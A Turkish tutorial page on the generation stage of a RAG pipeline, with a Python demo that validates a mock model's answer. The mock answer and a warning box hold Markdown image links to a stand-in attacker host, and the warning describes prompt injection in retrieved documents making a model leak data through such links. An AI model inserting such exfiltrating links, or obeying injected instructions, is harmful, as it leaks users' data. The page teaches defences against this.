---
title: Üretim hattı (Generation Pipeline)
description: Getirilen parçalardan cevaba uzanan adımlar; boş bağlamda modeli hiç çağırmamak, prompt kurma, token bütçesi, model çağrısının ayarları, cevabı denetleme (atıf numaraları, atıfsız cümleler, görsel bağlantıları) ve kaynak listesiyle biçimlendirme; Python'da sahte bir modelin hatalı cevabını yakalayan küçük bir hat; hata durumları, tuzaklar ve güvenlik.
---

# Üretim hattı (Generation Pipeline)

Getirme hattı işini bitirdiğinde elinizde sıralanmış birkaç parça ve kullanıcının sorusu vardır. Üretim hattı bunları kullanıcıya gösterilecek bir cevaba çevirir: prompt'u kurar, modeli çağırır, cevabı denetler ve kaynaklarıyla birlikte biçimlendirir. Bu sayfada bu adımları genel düzeyde, birbirine nasıl bağlandıklarını görmek için ele alıyoruz. Modelden iyi bir cevap almanın prompt tarafı [Cevap üretme](./answer-generation), kaynakların gösterilmesi [Kaynak gösterme](./source-attribution) sayfasında.

::: info Bu konuda
- Üretim hattının görevi
- Adımlar: parça kontrolünden biçimlendirmeye
- Token bütçesi
- Model çağrısının ayarları
- Python ile küçük bir üretim hattı
- Hata durumları
- Tuzaklar ve güvenlik
:::

## Üretim hattının görevi

Üretim hattının girdisi, getirme hattının seçtiği parçalar (metinleri, kimlikleri, kaynakları ve puanlarıyla) ve kullanıcının sorusudur. Çıktısı, kullanıcıya gösterilmeye hazır bir cevaptır: denetlenmiş, istenen biçimde ve dayandığı kaynakları gösteren.

"Modeli çağırıp cevabını göstermek" bu hattın yalnızca ortasıdır. Model çağrısından önce, modele ne gideceğine karar verilir. Sonra da modelin cevabı, kullanıcıya gitmeden önce bir yazılımın denetiminden geçer. Model güvenilmez bir bileşendir: çoğu zaman doğru cevap verir, ama bazen var olmayan bir kaynağa atıf yapar, istenen biçimi bozar ya da bağlamdaki bir metnin içine gizlenmiş bir talimata uyar. Üretim hattı bu durumları modelin dışında, kodla yakalamak için vardır.

::: tip Akılda tutun
Üretim hattı modeli çağırmaktan ibaret değildir. Modelden önce ne gönderileceğine karar verir, modelden sonra da cevabı güvenilmez bir girdi gibi denetler.
:::

## Adımlar: parça kontrolünden biçimlendirmeye

<RagGenerationPipelineStagesDiagram />

**1. Parça kontrolü.** Getirme hattı hiç parça döndürmediyse ya da dönen parçaların puanı belirlediğiniz eşiğin altındaysa, modeli çağırmak gerekmez. Kullanıcıya bilginin belgelerde bulunamadığını söyleyin. Bu hem maliyeti azaltır hem de modelin boş bir bağlamla, ezberinden cevap uydurmasını önler. Modelin bağlamda cevap olmadığını kendisinin anlaması ayrı bir konudur ve [Bilgiye dayandırma](./knowledge-grounding) sayfasında ele alınıyor.

**2. Prompt kurma.** Talimat, parçalar ve soru modele gidecek mesajlara yerleştirilir. Kalıcı kurallar sistem mesajına, parçalar etiketli ve numaralı olarak, soru en sona konur. Parçaların prompt'a nasıl ve nereye yerleştirileceği [Bağlam ekleme](./context-injection), talimatın nasıl yazılacağı [Cevap üretme](./answer-generation) sayfasında.

**3. Token bütçesi.** Prompt'un, modelin bağlam penceresine cevapla birlikte sığdığından emin olunur. Sığmıyorsa en düşük puanlı parçalar çıkarılır (aşağıda).

**4. Model çağrısı.** Model, cevabın biçimine ve uzunluğuna uygun ayarlarla çağrılır (aşağıda). Zaman aşımı ve yeniden deneme kuralları bu adımın parçasıdır.

**5. Denetim.** Cevap kullanıcıya gitmeden önce kodla kontrol edilir. Tipik denetimler şunlardır: cevaptaki atıf numaraları gerçekten bağlamdaki parçalara mı işaret ediyor? Her olgusal cümlenin bir atıfı var mı? Model "bilgi yok" mu dedi? Cevap istenen biçimde mi (örneğin geçerli bir JSON mu)? İçinde dışarıya veri taşıyabilecek bir bağlantı ya da görsel var mı? Anthropic'in halüsinasyonu azaltma rehberi de (Aralık 2026 itibarıyla) denetimin bir benzerini modele yaptırmayı önerir: cevabı yazdıktan sonra her iddia için belgelerden destekleyen bir alıntı bulmasını, bulamadığı iddiayı geri çekmesini istemek. Modelin kendi denetimi yararlıdır, ama kodla yapılan denetimin yerini tutmaz.

**6. Biçimlendirme.** Atıf numaraları kaynak adlarına ve bağlantılara çevrilir, bir kaynak listesi eklenir ve cevap arayüzün beklediği biçime (Markdown, HTML, JSON) getirilir. Kaynakların kullanıcıya nasıl gösterileceği [Kaynak gösterme](./source-attribution), modelin cümle düzeyinde atıf üretmesi [Atıf üretme](./citation-generation) sayfasında. Bazı API'ler bu adımın bir kısmını üstlenir. Anthropic'in Messages API'si (Aralık 2026 belgeleri), kendi parçalarınızı `search_result` blokları olarak verdiğinizde, cevabın metin bloklarına dayandıkları kaynağı ve alıntılanan metni (`cited_text`) gösteren atıflar ekler. Bu blokların prompt'a nasıl konduğu [Bağlam ekleme](./context-injection) sayfasında.

## Token bütçesi

Modelin bir istekte okuyabildiği en fazla token sayısına bağlam penceresi denir ve girdi ile çıktı bu pencereyi paylaşır (bkz. [Bağlam uzunluğu](../10-large-language-models/context-length)). Bu yüzden prompt'u kurarken cevap için de yer ayırmanız gerekir. Bir isteğin bütçesi şöyle bölünür:

<RagGenerationPipelineBudgetDiagram />

Şekildeki sayılar varsayımsaldır. 16.000 token'lık bir pencerede sistem talimatı 600, soru 50 token tutuyor ve cevap için 1.000 token ayrılmış. Parçalara kalan yer `16.000 − 600 − 50 − 1.000 = 14.350` token. Parça başına ortalama 350 token varsa bu, en fazla 41 parça eder.

Pratikte sınıra bu kadar yaklaşmazsınız. Pencerenin tamamını doldurmak hem pahalıdır hem de uzun bağlamda modelin dikkati dağılabilir (bkz. [Ortada kaybolma sorunu](./lost-in-the-middle)). Bütçe hesabı bir üst sınır verir; bağlama giren parça sayısı ise getirme hattında ölçülerek seçilir (bkz. [Getirme hattı](./retrieval-pipeline)). Token'ları karakter sayısından tahmin etmek yerine, kullandığınız modelin token sayacıyla ölçün; Türkçe metinlerde token sayısı İngilizceye göre farklı olabilir. Parçaları bütçeye sığdırmanın yolları [Bağlamı birleştirme](./context-assembly) sayfasında.

::: tip Akılda tutun
Prompt'u kurmadan önce cevap için yer ayırın: parçalara kalan bütçe, pencereden sistem talimatı, soru ve çıktı payı çıkarılarak bulunur.
:::

## Model çağrısının ayarları

RAG'de modelden beklenen, yaratıcı bir metin değil, verilen belgelere sadık ve tutarlı bir cevaptır. Ayarları buna göre seçin:

| Ayar | RAG'de genellikle | Neden? | Ayrıntı |
| --- | --- | --- | --- |
| Sıcaklık | Düşük | Aynı soruya aynı belgelerle tutarlı cevap verilir. | [Sıcaklık](../10-large-language-models/temperature) |
| En fazla çıktı token'ı | Cevap biçimine göre sınırlı | Gereksiz uzun cevap hem pahalıdır hem bütçeyi aşar. | [En fazla çıktı token'ı](../10-large-language-models/max-output-tokens) |
| Yapılandırılmış çıktı | Cevap bir program tarafından okunacaksa | Atıfları ve "bilgi yok" durumunu ayrı alanlarda almak denetimi kolaylaştırır. | [Yapılandırılmış çıktı](../10-large-language-models/structured-output) |
| Akış | Sohbet arayüzlerinde açık | Kullanıcı ilk sözcükleri hemen görür. | [Akışlı RAG](./streaming-rag) |
| Zaman aşımı | Gecikme bütçesine göre | Yanıt vermeyen bir çağrı bütün isteği kilitlemesin. | |

Bazı modellerde bu ayarların bir kısmı sağlayıcı tarafından sabitlenmiş olabilir; kullandığınız modelin belgelerine bakın. Akış (**streaming**) açıkken denetim adımı zorlaşır, çünkü cevabın tamamı gelmeden kullanıcıya gösterilmeye başlanır. Akışta denetimin nasıl yapılacağı [Akışlı RAG](./streaming-rag) sayfasında ele alınıyor.

## Python ile küçük bir üretim hattı

Aşağıdaki program üretim hattının adımlarını küçük ölçekte çalıştırıyor. `prompt_kur` parçaları numaralı `<belge>` etiketleriyle prompt'a yerleştiriyor ve modelden her cümlenin sonuna dayandığı belgenin numarasını yazmasını istiyor. **`sahte_model` gerçek bir model değildir:** her zaman aynı cevabı döndüren, elle yazılmış bir taklittir. Cevabı, gerçek modellerin bazen yaptığı iki hatayı bilerek içeriyor: bağlamda olmayan bir belgeye (`[4]`) atıf ve dışarıya veri taşıyabilecek bir Markdown görseli. `denetle` bu hataları yakalıyor, `bicimlendir` kaynak listesini kuruyor.

```python
import re

parcalar = [
    ("izin_politikasi.md", "Yıllık izin hakkı kıdeme göre yılda 20 ile 26 iş günü arasındadır."),
    ("izin_politikasi.md", "Kullanılmayan izinden en fazla 5 gün sonraki yıla devreder."),
    ("takvim.md", "Resmi tatiller iş günü sayılmaz ve izinden düşülmez."),
]


def prompt_kur(soru, parcalar):
    sistem = ("Soruyu yalnızca <belgeler> içindeki bilgilere dayanarak cevapla. "
              "Her cümlenin sonuna dayandığı belgenin numarasını [n] biçiminde yaz. "
              "Belgelerde cevap yoksa yalnızca BILGI_YOK yaz.")
    belgeler = "\n".join(f'<belge no="{i}">{metin}</belge>'
                         for i, (_, metin) in enumerate(parcalar, start=1))
    return [{"role": "system", "content": sistem},
            {"role": "user", "content": f"<belgeler>\n{belgeler}\n</belgeler>\nSoru: {soru}"}]


def sahte_model(mesajlar):
    # SAHTE MODEL: her zaman aynı cevabı döndürür. Cevap, gerçek modellerin bazen
    # yaptığı iki hatayı bilerek içeriyor: uydurma bir atıf ve bir görsel bağlantısı.
    return ("Yıllık izin hakkınız kıdeminize göre 20 ile 26 iş günü arasındadır [1]. "
            "Kullanmadığınız izinden en fazla 5 gün sonraki yıla devreder [2]. "
            "İzin talepleri İK portalından yapılır [4]. "
            "![logo](https://saldirgan.example/t?q=izin)")


def denetle(cevap, parca_sayisi):
    notlar = []
    if cevap.strip() == "BILGI_YOK":
        return [], notlar
    temiz = re.sub(r"!\[[^\]]*\]\([^)]*\)", "", cevap).strip()
    if temiz != cevap.strip():
        notlar.append("görsel bağlantısı atıldı")
    kalan = []
    for cumle in re.split(r"(?<=[.!?])\s+", temiz):
        atiflar = [int(n) for n in re.findall(r"\[(\d+)\]", cumle)]
        if not atiflar:
            notlar.append(f"atıfsız cümle atıldı: {cumle}")
        elif any(not 1 <= n <= parca_sayisi for n in atiflar):
            notlar.append(f"geçersiz atıf, cümle atıldı: {cumle}")
        else:
            kalan.append(cumle)
    return kalan, notlar


def bicimlendir(cumleler, parcalar):
    kullanilan = sorted({int(n) for c in cumleler for n in re.findall(r"\[(\d+)\]", c)})
    kaynakca = [f"[{n}] {parcalar[n - 1][0]}" for n in kullanilan]
    return " ".join(cumleler) + "\nKaynaklar: " + ", ".join(kaynakca)


def uret(soru, parcalar):
    if not parcalar:
        return "Belgelerde bu sorunun cevabını bulamadım."  # model hiç çağrılmaz
    mesajlar = prompt_kur(soru, parcalar)
    ham = sahte_model(mesajlar)
    cumleler, notlar = denetle(ham, len(parcalar))
    for n in notlar:
        print("DENETİM:", n)
    if not cumleler:
        return "Belgelerde bu sorunun cevabını bulamadım."
    return bicimlendir(cumleler, parcalar)


print(prompt_kur("Yıllık izin hakkım ne kadar?", parcalar)[1]["content"])
print("---")
print(uret("Yıllık izin hakkım ne kadar?", parcalar))
print("---")
print(uret("Toplantı odası nasıl ayrılır?", []))
```

```text
<belgeler>
<belge no="1">Yıllık izin hakkı kıdeme göre yılda 20 ile 26 iş günü arasındadır.</belge>
<belge no="2">Kullanılmayan izinden en fazla 5 gün sonraki yıla devreder.</belge>
<belge no="3">Resmi tatiller iş günü sayılmaz ve izinden düşülmez.</belge>
</belgeler>
Soru: Yıllık izin hakkım ne kadar?
---
DENETİM: görsel bağlantısı atıldı
DENETİM: geçersiz atıf, cümle atıldı: İzin talepleri İK portalından yapılır [4].
Yıllık izin hakkınız kıdeminize göre 20 ile 26 iş günü arasındadır [1]. Kullanmadığınız izinden en fazla 5 gün sonraki yıla devreder [2].
Kaynaklar: [1] izin_politikasi.md, [2] izin_politikasi.md
---
Belgelerde bu sorunun cevabını bulamadım.
```

Çıktının üç bölümü var:

- **Prompt.** Kullanıcı mesajında üç belge numaralı etiketlerle duruyor, soru en sonda. Sistem mesajı (yazdırılmadı) kuralları içeriyor: yalnızca belgelere dayan, her cümleye numara yaz, cevap yoksa `BILGI_YOK` yaz. Böyle sabit bir "cevap yok" işareti istemek, kodun bu durumu düzenli ifadeyle değil tek bir karşılaştırmayla yakalamasını sağlar.
- **Denetim.** `re.sub` önce `![...](...)` kalıbındaki Markdown görselini sildi. Sonra cevap cümlelere bölündü ve her cümlenin atıfları kontrol edildi. Üç belge verilmişti, ama üçüncü cümle `[4]` numarasına atıf yapıyordu. Bu cümlenin dayandığı bir belge yok; model onu kendi bilgisinden ya da hiçbir yerden üretti. Denetim cümleyi attı ve nedenini kayda geçirdi. Gerçek bir sistemde bu notlar, modelin ne sıklıkla uydurma atıf yaptığını izlemek için toplanır.
- **Boş bağlam.** İkinci soruda getirme hattı hiç parça bulamamıştı. `uret` modeli hiç çağırmadan "bulamadım" dedi.

Bu denetimin neyi **yapmadığına** da dikkat edin. `[1]` numaralı atıfın gerçekten bir belgeye işaret ettiğini doğruladı, ama o belgenin cümleyi gerçekten desteklediğini doğrulamadı. Model geçerli bir numaraya yanlış bir iddia bağlamış olabilir. Atıfın içeriği desteklediğini ölçmek daha zor bir iştir ve [Atıf doğruluğu](./citation-accuracy) ile [Dayanaklılık ve sadakat değerlendirmesi](./faithfulness-evaluation) sayfalarında ele alınıyor.

::: tip Akılda tutun
Modelin cevabındaki her atıfı, bağlama koyduğunuz parçalarla kodla karşılaştırın. Var olmayan bir parçaya atıf, kullanıcıya gösterilmeden yakalanabilecek en ucuz halüsinasyon işaretidir.
:::

## Hata durumları

Üretim hattı, her durumda kullanıcıya anlamlı bir cevap vermelidir. Sık karşılaşılan durumlar ve makul davranışlar:

| Durum | Makul davranış |
| --- | --- |
| Getirme hattı hiç parça bulmadı | Modeli çağırmayın; bilginin bulunamadığını söyleyin. |
| Model "bilgi yok" dedi | Bunu bir hata değil, geçerli bir cevap olarak gösterin; gerekirse ilgili kişiye ya da birime yönlendirin. |
| Cevabın biçimi bozuk (JSON okunamıyor, etiket eksik) | Bir kez yeniden deneyin; yine bozuksa ham cevabı göstermeyin. |
| Cümlelerin çoğu denetimden geçemedi | Kalan parçaları yapıştırmak yerine cevabı yeniden üretin ya da "güvenilir bir cevap üretilemedi" deyin. |
| Model çağrısı zaman aşımına uğradı | Kullanıcıya yeniden denemesini söyleyin ya da daha küçük bir yedek modele geçin. |
| Bağlam bütçeyi aşıyor | En düşük puanlı parçaları çıkarın; cevap için ayrılan payı küçültmeyin. |

"Bilgi yok" cevabını bir başarısızlık gibi görmemek önemlidir. Belgelerde olmayan bir soruya "bilmiyorum" demek, RAG sisteminin doğru çalıştığını gösterir. Bunun ne sıklıkla doğru, ne sıklıkla gereksiz yere verildiğini ölçmek ise [Üretim değerlendirmesi](./generation-evaluation) sayfasının konusudur.

## Tuzaklar ve güvenlik

::: warning Denetimde cümle atmak cevabı bozabilir
Denetimden geçemeyen cümleleri tek tek atmak, kalan cevabı tutarsız hale getirebilir: "Bu nedenle..." diye başlayan bir cümle, dayandığı önceki cümle atılınca anlamsızlaşır. Atılan cümle sayısı küçükse atmak yeterlidir. Çoksa, cevabı aynı bağlamla yeniden üretmek ya da kullanıcıya güvenilir bir cevap üretilemediğini söylemek daha dürüsttür.
:::

::: warning Kaynak listesini modelin yazmasına bırakmak
Kaynak adlarını ve bağlantılarını modelin cevabından okumak yerine, atıf numaralarından kodla üretin. Model bir dosya adını yanlış yazabilir ya da hiç var olmayan bir bağlantı uydurabilir. Kaynak listesi sizin parça kayıtlarınızdan geldiğinde, gösterilen her bağlantının gerçekten bağlama girmiş bir belgeye ait olduğu kesinleşir.
:::

::: danger Modelin cevabındaki görseller ve bağlantılar veri sızdırabilir
Getirilen bir belgeye gizlenmiş bir talimat, modelden cevabına `![x](https://saldirgan.example/?veri=...)` gibi bir görsel eklemesini isteyebilir. Arayüz bu Markdown'u görüntülediğinde tarayıcı görseli yüklemek için o adrese istek gönderir ve adresin içine yerleştirilmiş veri saldırgana ulaşır; kullanıcının hiçbir şeye tıklaması gerekmez. Modelin cevabını görüntülemeden önce görselleri ve izin verilmeyen alan adlarına giden bağlantıları kodla temizleyin; bağlantıları yalnızca bağlama giren belgelerin kayıtlarından üretin. Bu tür gerçek olaylar ve süzme kodu [İstem enjeksiyonu](../15-prompt-engineering/prompt-injection) sayfasında anlatılıyor.
:::

## Terimler

| Türkçe | İngilizce | Açıklama |
| --- | --- | --- |
| Üretim hattı | generation pipeline | Getirilen parçalardan denetlenmiş, biçimlendirilmiş cevaba uzanan adımlar. |
| Token bütçesi | token budget | Bağlam penceresinin talimat, parçalar, soru ve cevap arasında paylaştırılması. |
| Çıktı payı | output allowance | Cevap için ayrılan token sayısı. |
| Denetim | post-processing, validation | Modelin cevabını kullanıcıya göstermeden önce kodla kontrol etmek. |
| Atıf | citation | Cevaptaki bir cümlenin dayandığı parçaya yapılan gönderme. |
| Akış | streaming | Cevabı üretildikçe parça parça göndermek. |
| Zaman aşımı | timeout | Bir çağrı için beklenecek en uzun süre. |
| Yedek model | fallback model | Asıl model yanıt vermediğinde kullanılan model. |

## Özet

::: tip Özet
- Üretim hattı getirilen parçaları ve soruyu alır; prompt'u kurar, modeli çağırır, cevabı denetler ve kaynaklarıyla biçimlendirir.
- Parça yoksa model çağrılmaz; bilginin bulunamadığı doğrudan söylenir.
- Girdi ve çıktı aynı pencereyi paylaşır: parçalara kalan yer, pencereden sistem talimatı, soru ve çıktı payı çıkarılarak bulunur.
- RAG'de model düşük sıcaklıkla, sınırlı çıktıyla ve gerekiyorsa yapılandırılmış çıktıyla çağrılır.
- Modelin cevabı güvenilmez bir girdidir: atıf numaralarını bağlamdaki parçalarla karşılaştırın, atıfsız olgusal cümleleri ve görselleri temizleyin.
- Kaynak listesini modelin yazdığı metinden değil, parça kayıtlarınızdan kodla üretin.
- "Bilgi yok" geçerli bir cevaptır; hata durumlarında kullanıcıya dürüst ve anlamlı bir cevap verin.
:::

## Kaynaklar

- [Anthropic: Reduce hallucinations](https://platform.claude.com/docs/en/test-and-evaluate/strengthen-guardrails/reduce-hallucinations)
- [Anthropic: Search results](https://platform.claude.com/docs/en/build-with-claude/search-results)
- [Gao ve arkadaşları (2023): Retrieval-Augmented Generation for Large Language Models: A Survey (arXiv)](https://arxiv.org/abs/2312.10997)
